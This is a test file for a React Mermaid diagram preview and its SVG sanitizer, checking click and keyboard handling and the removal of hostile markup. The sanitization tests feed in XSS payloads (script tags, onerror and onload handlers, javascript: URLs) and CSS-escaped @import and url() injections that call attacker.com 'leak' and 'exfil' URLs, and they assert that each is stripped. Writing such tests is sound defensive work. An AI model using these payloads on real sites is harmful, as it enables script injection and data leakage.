import { JSDOM } from 'jsdom';
import React, { act } from 'react';
import { createRoot, type Root } from 'react-dom/client';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import {
  MermaidDiagramPreview,
  sanitizeMermaidSvg,
} from '@renderer/lib/ui/mermaid-diagram-preview';

describe('MermaidDiagramPreview', () => {
  let dom: JSDOM;
  let root: Root;
  let container: HTMLDivElement;

  beforeEach(() => {
    dom = new JSDOM('<!doctype html><html><body><div id="root"></div></body></html>');
    vi.stubGlobal('window', dom.window);
    vi.stubGlobal('document', dom.window.document);
    vi.stubGlobal('HTMLElement', dom.window.HTMLElement);
    vi.stubGlobal('Element', dom.window.Element);
    vi.stubGlobal('SVGElement', dom.window.SVGElement);
    vi.stubGlobal('Node', dom.window.Node);
    vi.stubGlobal('MouseEvent', dom.window.MouseEvent);
    vi.stubGlobal('PointerEvent', dom.window.PointerEvent);
    vi.stubGlobal('IS_REACT_ACT_ENVIRONMENT', true);
    vi.stubGlobal('requestAnimationFrame', (callback: FrameRequestCallback) =>
      dom.window.setTimeout(() => callback(Date.now()), 0)
    );
    vi.stubGlobal('cancelAnimationFrame', (id: number) => dom.window.clearTimeout(id));

    container = dom.window.document.getElementById('root') as HTMLDivElement;
    root = createRoot(container);
  });

  afterEach(() => {
    act(() => root.unmount());
    vi.unstubAllGlobals();
    dom.window.close();
  });

  it('expands without triggering parent click handlers', () => {
    const onExpand = vi.fn();
    const onParentClick = vi.fn();

    act(() => {
      root.render(
        React.createElement(
          'div',
          { onClick: onParentClick },
          React.createElement(MermaidDiagramPreview, {
            svg: "<svg xmlns='http://www.w3.org/2000/svg' width='120' height='40'></svg>",
            onExpand,
          })
        )
      );
    });

    const button = container.querySelector<HTMLButtonElement>(
      'button[aria-label="Expand Mermaid diagram"]'
    );
    expect(button).not.toBeNull();

    act(() => {
      button?.dispatchEvent(
        new dom.window.MouseEvent('click', { bubbles: true, cancelable: true })
      );
    });

    expect(onExpand).toHaveBeenCalledTimes(1);
    expect(onParentClick).not.toHaveBeenCalled();
  });

  it('expands linked diagram nodes instead of following their SVG anchors', () => {
    const onExpand = vi.fn();
    const onParentClick = vi.fn();

    act(() => {
      root.render(
        React.createElement(
          'div',
          { onClick: onParentClick },
          React.createElement(MermaidDiagramPreview, {
            svg: [
              "<svg xmlns='http://www.w3.org/2000/svg' width='120' height='40'>",
              "<a href='https://example.com/'><rect width='120' height='40'></rect></a>",
              '</svg>',
            ].join(''),
            onExpand,
          })
        )
      );
    });

    const linkedNode = container.querySelector<SVGRectElement>('rect');
    expect(linkedNode).not.toBeNull();

    const event = new dom.window.MouseEvent('click', { bubbles: true, cancelable: true });
    act(() => {
      linkedNode?.dispatchEvent(event);
    });

    expect(event.defaultPrevented).toBe(true);
    expect(onExpand).toHaveBeenCalledTimes(1);
    expect(onParentClick).not.toHaveBeenCalled();
  });

  it.each(['Enter', ' '])('expands preview with keyboard key "%s"', (key) => {
    const onExpand = vi.fn();
    const onParentKeyDown = vi.fn();

    act(() => {
      root.render(
        React.createElement(
          'div',
          { onKeyDown: onParentKeyDown },
          React.createElement(MermaidDiagramPreview, {
            svg: "<svg xmlns='http://www.w3.org/2000/svg' width='120' height='40'></svg>",
            onExpand,
          })
        )
      );
    });

    const preview = container.querySelector<HTMLDivElement>(
      '[aria-label="Expand Mermaid diagram preview"]'
    );
    expect(preview).not.toBeNull();

    const event = new dom.window.KeyboardEvent('keydown', { bubbles: true, cancelable: true, key });
    act(() => {
      preview?.dispatchEvent(event);
    });

    expect(event.defaultPrevented).toBe(true);
    expect(onExpand).toHaveBeenCalledTimes(1);
    expect(onParentKeyDown).not.toHaveBeenCalled();
  });

  it('sanitizes malicious SVG elements, event handlers, and unsafe URLs before rendering', () => {
    const onExpand = vi.fn();
    const maliciousSvg = [
      '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 120 40" onload="alert(1)">',
      '<style>#m1 .node > rect { fill: #fff; }</style>',
      '<script>alert(1)</script>',
      '<image href="x" onerror="alert(document.domain)" />',
      '<animate onbegin="alert(1)" attributeName="x" dur="1s" />',
      '<a href="javascript:alert(1)"><rect id="r1" width="120" height="40" onclick="alert(1)"></rect></a>',
      '<use href="#r1" />',
      '<use href="https://evil.example/sprite.svg#x" />',
      '<foreignObject width="100" height="30"><div xmlns="http://www.w3.org/1999/xhtml"><img src="x" onerror="alert(1)" /><span class="nodeLabel">Safe label</span></div></foreignObject>',
      '</svg>',
    ].join('');

    act(() => {
      root.render(
        React.createElement(MermaidDiagramPreview, {
          svg: maliciousSvg,
          onExpand,
        })
      );
    });

    const preview = container.querySelector<HTMLDivElement>(
      '[aria-label="Expand Mermaid diagram preview"]'
    );
    expect(preview).not.toBeNull();
    const html = preview?.innerHTML ?? '';
    expect(html).toContain('<svg');
    expect(preview?.querySelector('style')?.textContent).toBe('#m1 .node > rect { fill: #fff; }');
    expect(html).toContain('<rect id="r1" width="120" height="40">');
    expect(html).toContain('<use href="#r1">');
    expect(html).toContain('Safe label');
    expect(html).not.toContain('<script');
    expect(html).not.toContain('<image');
    expect(html).not.toContain('<img');
    expect(html).not.toContain('<animate');
    expect(html).not.toContain('onerror');
    expect(html).not.toContain('onload');
    expect(html).not.toContain('onbegin');
    expect(html).not.toContain('onclick');
    expect(html).not.toContain('javascript:');
    expect(html).not.toContain('evil.example');

    expect(sanitizeMermaidSvg('<img src="x" onerror="alert(1)">')).toBe('');
  });

  it('keeps encoded label text intact and is stable when applied repeatedly', () => {
    const svg =
      '<svg xmlns="http://www.w3.org/2000/svg"><g aria-label="a &amp; &quot;b&quot;"><text>x &amp; y &lt;z&gt; \'q\'</text></g></svg>';

    const once = sanitizeMermaidSvg(svg);
    expect(sanitizeMermaidSvg(once)).toBe(once);
    expect(sanitizeMermaidSvg(sanitizeMermaidSvg(once))).toBe(once);

    const parsed = new dom.window.DOMParser().parseFromString(once, 'image/svg+xml');
    expect(parsed.querySelector('text')?.textContent).toBe("x & y <z> 'q'");
    expect(parsed.querySelector('g')?.getAttribute('aria-label')).toBe('a & "b"');
  });

  it('blocks CSS-escaped @import and url() injection in style blocks and attributes', () => {
    const cssEscapeStyleSvg =
      '<svg xmlns="http://www.w3.org/2000/svg"><style>@\\69\\6d\\70\\6f\\72\\74 \\75\\72\\6c(\'https://attacker.com/evil.css\'); body { background-image: \\75\\72\\6c(\'https://attacker.com/leak\'); }</style><rect id="r1" width="10" height="10" style="background-image: \\75\\72\\6c(\'https://attacker.com/attr-leak\')" filter="\\u\\r\\l(\'https://attacker.com/filter-leak\')" mask="url(https://attacker.com/unclosed" fill="url(#safe-grad)"></rect></svg>';

    const sanitized = sanitizeMermaidSvg(cssEscapeStyleSvg);
    expect(sanitized).toContain('fill="url(#safe-grad)"');
    expect(sanitized).not.toContain('<style>');
    expect(sanitized).not.toContain('attacker.com');
    expect(sanitized).not.toContain('style=');
    expect(sanitized).not.toContain('filter=');
    expect(sanitized).not.toContain('mask=');

    const escapedStyleOnly =
      '<svg xmlns="http://www.w3.org/2000/svg"><style>body { background-image: \\75\\72\\6c(\'https://attacker.com/leak\'); }</style><rect width="10" height="10"></rect></svg>';
    expect(sanitizeMermaidSvg(escapedStyleOnly)).not.toContain('attacker.com');
    expect(sanitizeMermaidSvg(escapedStyleOnly)).not.toContain('<style>');
  });

  it('blocks CSS escape sequences and unclosed url() tokens in styles and attributes while preserving fragment url() references', () => {
    const exploitSvg = [
      '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100">',
      "<style>@\\69 mport 'https://attacker.com/payload.css';</style>",
      "<style>#m1 .node { background: url('https://attacker.com/unclosed'; }</style>",
      '<style>#m1 .safe { fill: url(#grad1); stroke: #333; }</style>',
      '<defs><linearGradient id="grad1"><stop offset="0%" stop-color="#fff"/></linearGradient></defs>',
      '<rect id="r-escaped" width="100" height="100" style="fill: \\75rl(\'https://attacker.com/tracking\')"/>',
      '<rect id="r-unclosed" width="100" height="100" style="fill: url(#grad1); background: url(\'https://attacker.com/exfil\'"/>',
      '<rect id="r-comment" width="100" height="100" style="fill: u/**/rl(\'https://attacker.com/comment\')"/>',
      '<rect id="r-safe" width="100" height="100" fill="url(#grad1)" style="fill: url(\'#grad1\')"/>',
      '</svg>',
    ].join('');

    const sanitized = sanitizeMermaidSvg(exploitSvg);
    expect(sanitized).toContain('<style>#m1 .safe { fill: url(#grad1); stroke: #333; }</style>');
    expect(sanitized).toContain(
      '<rect id="r-safe" width="100" height="100" fill="url(#grad1)" style="fill: url(&#39;#grad1&#39;)">'
    );
    expect(sanitized).toContain('<rect id="r-escaped" width="100" height="100">');
    expect(sanitized).toContain('<rect id="r-unclosed" width="100" height="100">');
    expect(sanitized).toContain('<rect id="r-comment" width="100" height="100">');
    expect(sanitized).not.toContain('attacker.com');
    expect(sanitized).not.toContain('mport');
  });
});
